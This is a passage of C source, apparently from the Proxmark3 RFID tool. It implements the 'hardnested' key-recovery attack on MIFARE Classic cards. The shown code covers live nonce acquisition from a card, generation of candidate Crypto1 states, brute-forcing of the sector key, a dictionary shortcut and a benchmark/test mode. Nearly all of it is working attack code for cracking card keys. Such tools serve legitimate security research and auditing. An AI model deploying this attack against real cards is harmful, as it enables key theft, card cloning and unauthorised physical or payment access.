                                statelist_t *current_candidates = add_more_candidates();

                                // Check for cached results and add them first
                                bool odd_completed = false;
                                if (sl_cache[p][r][ODD_STATE].cache_status == COMPLETED) {
                                    add_cached_states(current_candidates, 2 * p, 2 * r, ODD_STATE);
                                    odd_completed = true;
                                }
                                bool even_completed = false;
                                if (sl_cache[q][s][EVEN_STATE].cache_status == COMPLETED) {
                                    add_cached_states(current_candidates, 2 * q, 2 * s, EVEN_STATE);
                                    even_completed = true;
                                }

                                bool work_required = true;

                                // if there had been two cached results, there is no more work to do
                                if (even_completed && odd_completed) {
                                    work_required = false;
                                }

                                // if there had been one cached empty result, there is no need to calculate the other part:
                                if (work_required) {
                                    if (even_completed && !current_candidates->len[EVEN_STATE]) {
                                        current_candidates->len[ODD_STATE] = 0;
                                        current_candidates->states[ODD_STATE] = NULL;
                                        work_required = false;
                                    }
                                    if (odd_completed && !current_candidates->len[ODD_STATE]) {
                                        current_candidates->len[EVEN_STATE] = 0;
                                        current_candidates->states[EVEN_STATE] = NULL;
                                        work_required = false;
                                    }
                                }

                                if (work_required == false) {
                                    pthread_mutex_unlock(&statelist_cache_mutex);
                                    pthread_mutex_unlock(&book_of_work_mutex);
                                } else {
                                    // we really need to calculate something
                                    if (even_completed) { // we had one cache hit with non-zero even states
                                        // PrintAndLogEx(INFO, "Thread #%u: start working on  odd states p=%2d, r=%2d...", my_thread_number, p, r);
                                        sl_cache[p][r][ODD_STATE].cache_status = WORK_IN_PROGRESS;
                                        pthread_mutex_unlock(&statelist_cache_mutex);
                                        pthread_mutex_unlock(&book_of_work_mutex);
                                        add_matching_states(current_candidates, 2 * p, 2 * r, ODD_STATE);
                                        work_required = false;
                                    } else if (odd_completed) { // we had one cache hit with non-zero odd_states
                                        // PrintAndLogEx(INFO, "Thread #%u: start working on even states q=%2d, s=%2d...", my_thread_number, q, s);
                                        sl_cache[q][s][EVEN_STATE].cache_status = WORK_IN_PROGRESS;
                                        pthread_mutex_unlock(&statelist_cache_mutex);
                                        pthread_mutex_unlock(&book_of_work_mutex);
                                        add_matching_states(current_candidates, 2 * q, 2 * s, EVEN_STATE);
                                        work_required = false;
                                    }
                                }

                                if (work_required) { // we had no cached result. Need to calculate both odd and even
                                    sl_cache[p][r][ODD_STATE].cache_status = WORK_IN_PROGRESS;
                                    sl_cache[q][s][EVEN_STATE].cache_status = WORK_IN_PROGRESS;
                                    pthread_mutex_unlock(&statelist_cache_mutex);
                                    pthread_mutex_unlock(&book_of_work_mutex);

                                    add_matching_states(current_candidates, 2 * p, 2 * r, ODD_STATE);
                                    if (current_candidates->len[ODD_STATE]) {
                                        // PrintAndLogEx(INFO, "Thread #%u: start working on even states q=%2d, s=%2d...", my_thread_number, q, s);
                                        add_matching_states(current_candidates, 2 * q, 2 * s, EVEN_STATE);
                                    } else { // no need to calculate even states yet
                                        pthread_mutex_lock(&statelist_cache_mutex);
                                        sl_cache[q][s][EVEN_STATE].cache_status = TO_BE_DONE;
                                        pthread_mutex_unlock(&statelist_cache_mutex);
                                        current_candidates->len[EVEN_STATE] = 0;
                                        current_candidates->states[EVEN_STATE] = NULL;
                                    }
                                }

                                // update book of work
                                pthread_mutex_lock(&book_of_work_mutex);
                                book_of_work[p][q][r][s] = COMPLETED;
                                pthread_mutex_unlock(&book_of_work_mutex);

                                // if ((uint64_t)current_candidates->len[ODD_STATE] * current_candidates->len[EVEN_STATE]) {
                                // PrintAndLogEx(INFO, "Candidates for p=%2u, q=%2u, r=%2u, s=%2u: %" PRIu32 " * %" PRIu32 " = %" PRIu64 " (2^%0.1f)\n",
                                // 2*p, 2*q, 2*r, 2*s, current_candidates->len[ODD_STATE], current_candidates->len[EVEN_STATE],
                                // (uint64_t)current_candidates->len[ODD_STATE] * current_candidates->len[EVEN_STATE],
                                // log((uint64_t)current_candidates->len[ODD_STATE] * current_candidates->len[EVEN_STATE])/log(2));
                                // uint32_t estimated_odd = estimated_num_states_part_sum(best_first_bytes[0], p, r, ODD_STATE);
                                // uint32_t estimated_even= estimated_num_states_part_sum(best_first_bytes[0], q, s, EVEN_STATE);
                                // uint64_t estimated_total = (uint64_t)estimated_odd * estimated_even;
                                // PrintAndLogEx(INFO, "Estimated: %" PRIu32 " * %" PRIu32 " = %" PRIu64 " (2^%0.1f)\n", estimated_odd, estimated_even, estimated_total, log(estimated_total) / log(2));
                                // if (estimated_odd < current_candidates->len[ODD_STATE] || estimated_even < current_candidates->len[EVEN_STATE]) {
                                // PrintAndLogEx(INFO, "############################################################################ERROR! ESTIMATED < REAL !!!\n");
                                // //exit(2);
                                // }
                                // }
                            }
                        }
                    }
                }
            }
        }
    } while (there_might_be_more_work);

    return NULL;
}


static void generate_candidates(uint8_t sum_a0_idx, uint8_t sum_a8_idx) {

    // create mutexes for accessing the statelist cache and our "book of work"
    pthread_mutex_init(&statelist_cache_mutex, NULL);
    pthread_mutex_init(&book_of_work_mutex, NULL);

    init_book_of_work();

    // walk the work in one thread - each statelist build below uses every core - so no
    // thread here can ever wait on a statelist another one is still filling
    uint16_t sums1[3] = { sum_a0_idx, sum_a8_idx, 1 };
    generate_candidates_worker_thread(sums1);

    maximum_states = 0;
    for (statelist_t *sl = candidates; sl != NULL; sl = sl->next) {
        maximum_states += (uint64_t)sl->len[ODD_STATE] * sl->len[EVEN_STATE];
    }

    for (uint8_t i = 0; i < NUM_SUMS; i++) {
        if (nonces[best_first_bytes[0]].sum_a8_guess[i].sum_a8_idx == sum_a8_idx) {
            nonces[best_first_bytes[0]].sum_a8_guess[i].num_states = maximum_states;
            break;
        }
    }
    update_expected_brute_force(best_first_bytes[0]);

    hardnested_print_progress(num_acquired_nonces, "Apply Sum(a8) and all bytes bitflip properties", nonces[best_first_bytes[0]].expected_num_brute_force, 0);
}

static void free_candidates_memory(statelist_t *sl) {
    if (sl == NULL)
        return;

    free_candidates_memory(sl->next);
    sl->len[0] = 0;
    sl->len[1] = 0;
    free(sl);
}

static void pre_XOR_nonces(void) {
    // prepare acquired nonces for faster brute forcing.

    // XOR the cryptoUID and its parity
    for (uint16_t i = 0; i < 256; i++) {
        noncelistentry_t *test_nonce = nonces[i].first;
        while (test_nonce != NULL) {
            test_nonce->nonce_enc ^= cuid;
            test_nonce->par_enc ^= oddparity8(cuid >>  0 & 0xff) << 0;
            test_nonce->par_enc ^= oddparity8(cuid >>  8 & 0xff) << 1;
            test_nonce->par_enc ^= oddparity8(cuid >> 16 & 0xff) << 2;
            test_nonce->par_enc ^= oddparity8(cuid >> 24 & 0xff) << 3;
            test_nonce = test_nonce->next;
        }
    }
}

static bool brute_force(uint64_t *found_key) {
    if (known_target_key != -1) {
        TestIfKeyExists(known_target_key);
    }
    return brute_force_bs(NULL, candidates, cuid, num_acquired_nonces, maximum_states, nonces, best_first_bytes, found_key);
}

static uint16_t SumProperty(struct Crypto1State *s) {
    uint16_t sum_odd = PartialSumProperty(s->odd, ODD_STATE);
    uint16_t sum_even = PartialSumProperty(s->even, EVEN_STATE);
    return (sum_odd * (16 - sum_even) + (16 - sum_odd) * sum_even);
}

static void Tests(void) {

    if (known_target_key == -1)
        return;

    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        uint32_t *bitset = nonces[best_first_bytes[0]].states_bitarray[odd_even];
        if (!test_bit24(bitset, test_state[odd_even])) {
            PrintAndLogEx(WARNING, "BUG: known target key's " _YELLOW_("%s") " state is not member of first nonce byte's ( 0x%02x ) states_bitarray!",
                          odd_even == EVEN_STATE ? "even" : "odd ",
                          best_first_bytes[0]);
        }
    }
    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        uint32_t *bitset = all_bitflips_bitarray[odd_even];
        if (!test_bit24(bitset, test_state[odd_even])) {
            PrintAndLogEx(WARNING, "BUG: known target key's " _YELLOW_("%s") " state is not member of all_bitflips_bitarray!",
                          odd_even == EVEN_STATE ? "even" : "odd ");
        }
    }
}

static void Tests2(void) {

    if (known_target_key == -1)
        return;

    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        uint32_t *bitset = nonces[best_first_byte_smallest_bitarray].states_bitarray[odd_even];
        if (!test_bit24(bitset, test_state[odd_even])) {
            PrintAndLogEx(WARNING, "BUG: known target key's " _YELLOW_("%s") " state is not member of first nonce byte's ( 0x%02x ) states_bitarray!",
                          odd_even == EVEN_STATE ? "even" : "odd ",
                          best_first_byte_smallest_bitarray);
        }
    }

    for (odd_even_t odd_even = EVEN_STATE; odd_even <= ODD_STATE; odd_even++) {
        uint32_t *bitset = all_bitflips_bitarray[odd_even];
        if (!test_bit24(bitset, test_state[odd_even])) {
            PrintAndLogEx(WARNING, "BUG: known target key's " _YELLOW_("%s") " state is not member of all_bitflips_bitarray!",
                          odd_even == EVEN_STATE ? "even" : "odd ");
        }
    }
}

static uint16_t real_sum_a8 = 0;

static void set_test_state(uint8_t byte) {
    struct Crypto1State *pcs;
    pcs = crypto1_create(known_target_key);
    crypto1_byte(pcs, (cuid >> 24) ^ byte, true);
    test_state[ODD_STATE] = pcs->odd & 0x00ffffff;
    test_state[EVEN_STATE] = pcs->even & 0x00ffffff;
    real_sum_a8 = SumProperty(pcs);
    crypto1_destroy(pcs);
}

static void init_it_all(void) {
    memset(nonces, 0, sizeof(nonces));
    maximum_states = 0;
    best_first_byte_smallest_bitarray = 0;
    first_byte_Sum = 0;
    first_byte_par_sum = 0;
    first_byte_num = 0;
    write_stats = false;
    all_bitflips_bitarray[0] = NULL;
    all_bitflips_bitarray[1] = NULL;
    num_all_bitflips_bitarray[0] = 0;
    num_all_bitflips_bitarray[1] = 0;
    all_bitflips_bitarray_dirty[0] = false;
    all_bitflips_bitarray_dirty[1] = false;
    last_sample_clock = 0;
    sample_period = 0;
    num_keys_tested = 0;
    candidates = NULL;
    num_acquired_nonces = 0;
    start_time = 0;
    num_effective_bitflips[0] = 0;
    num_effective_bitflips[1] = 0;
    num_all_effective_bitflips = 0;
    num_1st_byte_effective_bitflips = 0;
    hardnested_stage = CHECK_1ST_BYTES;
    known_target_key = 0;
    test_state[0] = 0;
    test_state[1] = 0;
    brute_force_per_second = 0;
    init_book_of_work();
    real_sum_a8 = 0;

    memset(effective_bitflip, 0, sizeof(effective_bitflip));
    memset(all_effective_bitflip, 0, sizeof(all_effective_bitflip));
    memset(bitflip_bitarrays, 0, sizeof(bitflip_bitarrays));
    memset(count_bitflip_bitarrays, 0, sizeof(count_bitflip_bitarrays));
    memset(part_sum_a0_bitarrays, 0, sizeof(part_sum_a0_bitarrays));
    memset(part_sum_a8_bitarrays, 0, sizeof(part_sum_a8_bitarrays));
    memset(sum_a0_bitarrays, 0, sizeof(sum_a0_bitarrays));
}

// dictionary keys that fit the nonces. With a card, a key only counts after an auth to the target
static bool hardnested_dict_check(uint32_t uid, const uint32_t *nt_enc, const uint8_t *par_enc, uint16_t num, const uint8_t *dict_keys, uint32_t dict_cnt,
                                  bool card, uint8_t trgBlockNo, uint8_t trgKeyType, uint64_t *foundkey) {

    uint8_t fit[MIFARE_KEY_SIZE * 16] = {0};
    uint32_t n = mf_nested_dict_filter(uid, nt_enc, par_enc, num, dict_keys, dict_cnt, fit, ARRAYLEN(fit) / MIFARE_KEY_SIZE);
    if (n == 0) {
        return false;
    }

    // no card to confirm on, few nonces let wrong keys fit
    if (card == false) {
        if ((num < 8) || (n != 1)) {
            return false;
        }
        *foundkey = bytes_to_num(fit, MIFARE_KEY_SIZE);
        return true;
    }
    return (mf_check_keys(trgBlockNo, trgKeyType, true, n, fit, foundkey) == PM3_SUCCESS);
}

int mfnestedhard(uint8_t blockNo, uint8_t keyType, uint8_t *key, uint8_t trgBlockNo, uint8_t trgKeyType, uint8_t *trgkey, bool nonce_file_read, bool nonce_file_write, bool slow, int tests, uint64_t *foundkey, char *filename,
                 const uint8_t *dict_keys, uint32_t dict_cnt) {
    char progress_text[80];
    char instr_set[12] = {0};

    // a few nested nonces first, a dictionary key that fits saves the tables and the brute force
    if ((tests == 0) && (nonce_file_read == false) && (nonce_file_write == false) && (trgkey == NULL) && dict_cnt) {
        uint32_t d_cuid = 0, d_nt[10] = {0};
        uint8_t d_par[10] = {0};
        uint16_t d_num = 0;
        if ((mf_acquire_nested_nonces(blockNo, keyType, key, trgBlockNo, trgKeyType, 5, true, false, &d_cuid, d_nt, d_par, &d_num) == PM3_SUCCESS) &&
                hardnested_dict_check(d_cuid, d_nt, d_par, d_num, dict_keys, dict_cnt, true, trgBlockNo, trgKeyType, foundkey)) {
            PrintAndLogEx(SUCCESS, "Target block " _GREEN_("%3u") " key type " _GREEN_("%c") " -- found valid key [ " _GREEN_("%012" PRIX64) " ] ( dictionary )",
                          trgBlockNo, (trgKeyType == MF_KEY_B) ? 'B' : 'A', *foundkey);
            return PM3_SUCCESS;
        }
    }

    get_SIMD_instruction_set(instr_set);

    // initialize static arrays
    memset(part_sum_count, 0, sizeof(part_sum_count));
    init_it_all();

    // live attack: the device collects the first nonces while the client sets up
    bool init_sent = false;
    if ((tests == 0) && (nonce_file_read == false)) {
        send_acquire_request(blockNo, keyType, key, trgBlockNo, trgKeyType, MF_ACQ_INIT | (slow ? MF_ACQ_SLOW : 0));
        last_sample_clock = msclock();
        init_sent = true;
    }

    srand((unsigned) time(NULL));
    brute_force_per_second = brute_force_benchmark();
    write_stats = false;

    if (tests) {
        // set the correct locale for the stats printing
        write_stats = true;
        setlocale(LC_NUMERIC, "");
        for (uint32_t i = 0; i < tests; i++) {
            start_time = msclock();
            print_progress_header();
            snprintf(progress_text, sizeof(progress_text), "Brute force benchmark: %1.0f million (2^%1.1f) keys/s", brute_force_per_second / 1000000, log(brute_force_per_second) / log(2.0));
            hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
            snprintf(progress_text, sizeof(progress_text), "Starting Test #%" PRIu32 " ...", i + 1);
            hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);

            if (trgkey != NULL) {
                known_target_key = bytes_to_num(trgkey, 6);
            } else {
                known_target_key = -1;
            }

            init_bitflip_bitarrays();
            init_part_sum_bitarrays();
            init_sum_bitarrays();
            init_allbitflips_array();
            init_nonce_memory();
            update_reduction_rate(0.0, true);

            stats_line[0] = '\0';
            int res = simulate_acquire_nonces();
            if (res != PM3_SUCCESS) {
                return res;
            }

            set_test_state(best_first_bytes[0]);

            Tests();
            free_bitflip_bitarrays();

            stats_add("%" PRIu16 ";%1.1f;", sums[first_byte_Sum], log(p_K0[first_byte_Sum]) / log(2.0));
            stats_add("%" PRIu16 ";%1.1f;", sums[nonces[best_first_bytes[0]].sum_a8_guess[0].sum_a8_idx], log(p_K[nonces[best_first_bytes[0]].sum_a8_guess[0].sum_a8_idx]) / log(2.0));
            stats_add("%" PRIu16 ";", real_sum_a8);

#ifdef DEBUG_KEY_ELIMINATION
            failstr[0] = '\0';
#endif
            bool key_found = false;
            num_keys_tested = 0;
            uint32_t num_odd = nonces[best_first_byte_smallest_bitarray].num_states_bitarray[ODD_STATE];
            uint32_t num_even = nonces[best_first_byte_smallest_bitarray].num_states_bitarray[EVEN_STATE];
            float expected_brute_force1 = (float)num_odd * num_even / 2.0;
            float expected_brute_force2 = nonces[best_first_bytes[0]].expected_num_brute_force;
            stats_add("%1.1f;%1.1f;", log(expected_brute_force1) / log(2.0), log(expected_brute_force2) / log(2.0));

            if (expected_brute_force1 < expected_brute_force2) {
                hardnested_print_progress(num_acquired_nonces, "(Ignoring Sum(a8) properties)", expected_brute_force1, 0);
                set_test_state(best_first_byte_smallest_bitarray);
                add_bitflip_candidates(best_first_byte_smallest_bitarray);
                Tests2();
                maximum_states = 0;
                for (statelist_t *sl = candidates; sl != NULL; sl = sl->next) {
                    maximum_states += (uint64_t)sl->len[ODD_STATE] * sl->len[EVEN_STATE];
                }

                best_first_bytes[0] = best_first_byte_smallest_bitarray;
                pre_XOR_nonces();
                prepare_bf_test_nonces(nonces, best_first_bytes[0]);

                key_found = brute_force(foundkey);
                free(candidates->states[ODD_STATE]);
                free(candidates->states[EVEN_STATE]);
                free_candidates_memory(candidates);
                candidates = NULL;
            } else {

                pre_XOR_nonces();
                prepare_bf_test_nonces(nonces, best_first_bytes[0]);

                qsort(nonces[best_first_bytes[0]].sum_a8_guess, NUM_SUMS, sizeof(guess_sum_a8_t), compare_sum_a8_guess_per_state);

                // the cache is keyed on the partial sums, and Sum(a0), the first byte and the nonces
                // do not change any more here, so every guess can reuse the lists built before it
                init_statelist_cache();

                for (uint8_t j = 0; j < NUM_SUMS && !key_found; j++) {
                    float expected_brute_force = nonces[best_first_bytes[0]].expected_num_brute_force;
                    snprintf(progress_text, sizeof(progress_text), "(%d. guess: Sum(a8) = %" PRIu16 ")", j + 1, sums[nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx]);
                    hardnested_print_progress(num_acquired_nonces, progress_text, expected_brute_force, 0);
                    if (sums[nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx] != real_sum_a8) {
                        snprintf(progress_text, sizeof(progress_text), "(Estimated Sum(a8) is WRONG! Correct Sum(a8) = %" PRIu16 ")", real_sum_a8);
                        hardnested_print_progress(num_acquired_nonces, progress_text, expected_brute_force, 0);
                    }
                    generate_candidates(first_byte_Sum, nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx);

                    key_found = brute_force(foundkey);
                    free_candidates_memory(candidates);
                    candidates = NULL;
                    if (key_found == false) {
                        // update the statistics
                        nonces[best_first_bytes[0]].sum_a8_guess[j].prob = 0;
                        nonces[best_first_bytes[0]].sum_a8_guess[j].num_states = 0;
                        // and calculate new expected number of brute forces
                        update_expected_brute_force(best_first_bytes[0]);
                    }
                }

                free_statelist_cache();
            }
#ifdef DEBUG_KEY_ELIMINATION
            stats_add("%1.1f;%1.0f;%c;%s\n",
                      log(num_keys_tested) / log(2.0),
                      (float)num_keys_tested / brute_force_per_second,
                      key_found ? 'Y' : 'N',
                      failstr
                     );
#else
            stats_add("%1.1f;%1.0f;%d\n",
                      log(num_keys_tested) / log(2.0),
                      (float)num_keys_tested / brute_force_per_second,
                      key_found
                     );
#endif
            appendFileTXT("hardnested_stats.txt", stats_line);

            free_nonces_memory();
            free_bitarray(all_bitflips_bitarray[ODD_STATE]);
            free_bitarray(all_bitflips_bitarray[EVEN_STATE]);
            free_sum_bitarrays();
            free_part_sum_bitarrays();
        }

    } else {

        start_time = msclock();
        print_progress_header();
        snprintf(progress_text, sizeof(progress_text), "Brute force benchmark: %1.0f million (2^%1.1f) keys/s", brute_force_per_second / 1000000, log(brute_force_per_second) / log(2.0));
        hardnested_print_progress(0, progress_text, (float)(1LL << 47), 0);
        init_bitflip_bitarrays();
        init_part_sum_bitarrays();
        init_sum_bitarrays();
        init_allbitflips_array();
        init_nonce_memory();
        update_reduction_rate(0.0, true);

        int res;
        if (nonce_file_read) {  // use pre-acquired data from file nonces.bin

            res = read_nonce_file(filename);

            // the file's first nonces, no card to check a fitting key on
            if ((res == PM3_SUCCESS) && dict_cnt && hardnested_dict_check(cuid, dict_nt_enc, dict_par_enc, dict_num, dict_keys, dict_cnt, false, 0, 0, foundkey)) {
                char keystr[19];
                snprintf(keystr, sizeof(keystr), "%012" PRIX64 " ", *foundkey);
                hardnested_print_key_found_progress(num_acquired_nonces, keystr);
                res = PM3_ENODATA;
            }

            if (res != PM3_SUCCESS) {
                free_bitflip_bitarrays();
                free_nonces_memory();
                free_bitarray(all_bitflips_bitarray[ODD_STATE]);
                free_bitarray(all_bitflips_bitarray[EVEN_STATE]);
                free_sum_bitarrays();
                free_part_sum_bitarrays();
                return (res == PM3_ENODATA) ? PM3_SUCCESS : res;
            }

            hardnested_stage = CHECK_1ST_BYTES | CHECK_2ND_BYTES;
            update_nonce_data(false);
            float brute_force_depth;
            shrink_key_space(&brute_force_depth);

        } else { // acquire nonces.

            res = acquire_nonces(blockNo, keyType, key, trgBlockNo, trgKeyType, nonce_file_write, slow, filename, init_sent);

            if (res != PM3_SUCCESS) {
                free_bitflip_bitarrays();
                free_nonces_memory();
                free_bitarray(all_bitflips_bitarray[ODD_STATE]);
                free_bitarray(all_bitflips_bitarray[EVEN_STATE]);
                free_sum_bitarrays();
                free_part_sum_bitarrays();
                return res;
            }
        }

        if (trgkey != NULL) {
            known_target_key = bytes_to_num(trgkey, 6);
            set_test_state(best_first_bytes[0]);
        } else {
            known_target_key = -1;
        }

        Tests();

        free_bitflip_bitarrays();
        bool key_found = false;
        num_keys_tested = 0;
        uint32_t num_odd = nonces[best_first_byte_smallest_bitarray].num_states_bitarray[ODD_STATE];
        uint32_t num_even = nonces[best_first_byte_smallest_bitarray].num_states_bitarray[EVEN_STATE];
        float expected_brute_force1 = (float)num_odd * num_even / 2.0;
        float expected_brute_force2 = nonces[best_first_bytes[0]].expected_num_brute_force;

        if (expected_brute_force1 < expected_brute_force2) {
            hardnested_print_progress(num_acquired_nonces, "(Ignoring Sum(a8) properties)", expected_brute_force1, 0);
            set_test_state(best_first_byte_smallest_bitarray);
            add_bitflip_candidates(best_first_byte_smallest_bitarray);
            Tests2();
            maximum_states = 0;

            for (statelist_t *sl = candidates; sl != NULL; sl = sl->next) {
                maximum_states += (uint64_t)sl->len[ODD_STATE] * sl->len[EVEN_STATE];
            }

            best_first_bytes[0] = best_first_byte_smallest_bitarray;
            pre_XOR_nonces();
            prepare_bf_test_nonces(nonces, best_first_bytes[0]);

            key_found = brute_force(foundkey);
            free(candidates->states[ODD_STATE]);
            free(candidates->states[EVEN_STATE]);
            free_candidates_memory(candidates);
            candidates = NULL;
        } else {

            pre_XOR_nonces();
            prepare_bf_test_nonces(nonces, best_first_bytes[0]);

            qsort(nonces[best_first_bytes[0]].sum_a8_guess, NUM_SUMS, sizeof(guess_sum_a8_t), compare_sum_a8_guess_per_state);

            // the cache is keyed on the partial sums, and Sum(a0), the first byte and the nonces
            // do not change any more here, so every guess can reuse the lists built before it
            init_statelist_cache();

            for (uint8_t j = 0; j < NUM_SUMS && !key_found; j++) {
                float expected_brute_force = nonces[best_first_bytes[0]].expected_num_brute_force;
                snprintf(progress_text, sizeof(progress_text), "(%d. guess: Sum(a8) = %" PRIu16 ")", j + 1, sums[nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx]);
                hardnested_print_progress(num_acquired_nonces, progress_text, expected_brute_force, 0);

                if (trgkey != NULL && sums[nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx] != real_sum_a8) {
                    snprintf(progress_text, sizeof(progress_text), "(Estimated Sum(a8) is WRONG! Correct Sum(a8) = %" PRIu16 ")", real_sum_a8);
                    hardnested_print_progress(num_acquired_nonces, progress_text, expected_brute_force, 0);
                }

                generate_candidates(first_byte_Sum, nonces[best_first_bytes[0]].sum_a8_guess[j].sum_a8_idx);
                key_found = brute_force(foundkey);
                free_candidates_memory(candidates);
                candidates = NULL;
                if (key_found == false) {
                    // update the statistics
                    nonces[best_first_bytes[0]].sum_a8_guess[j].prob = 0;
                    nonces[best_first_bytes[0]].sum_a8_guess[j].num_states = 0;
                    // and calculate new expected number of brute forces
                    update_expected_brute_force(best_first_bytes[0]);
                }
            }

            free_statelist_cache();
        }

        free_nonces_memory();
        free_bitarray(all_bitflips_bitarray[ODD_STATE]);
        free_bitarray(all_bitflips_bitarray[EVEN_STATE]);
        free_sum_bitarrays();
        free_part_sum_bitarrays();

        return (key_found) ? PM3_SUCCESS : PM3_EFAILED;
    }

    return PM3_SUCCESS;
}
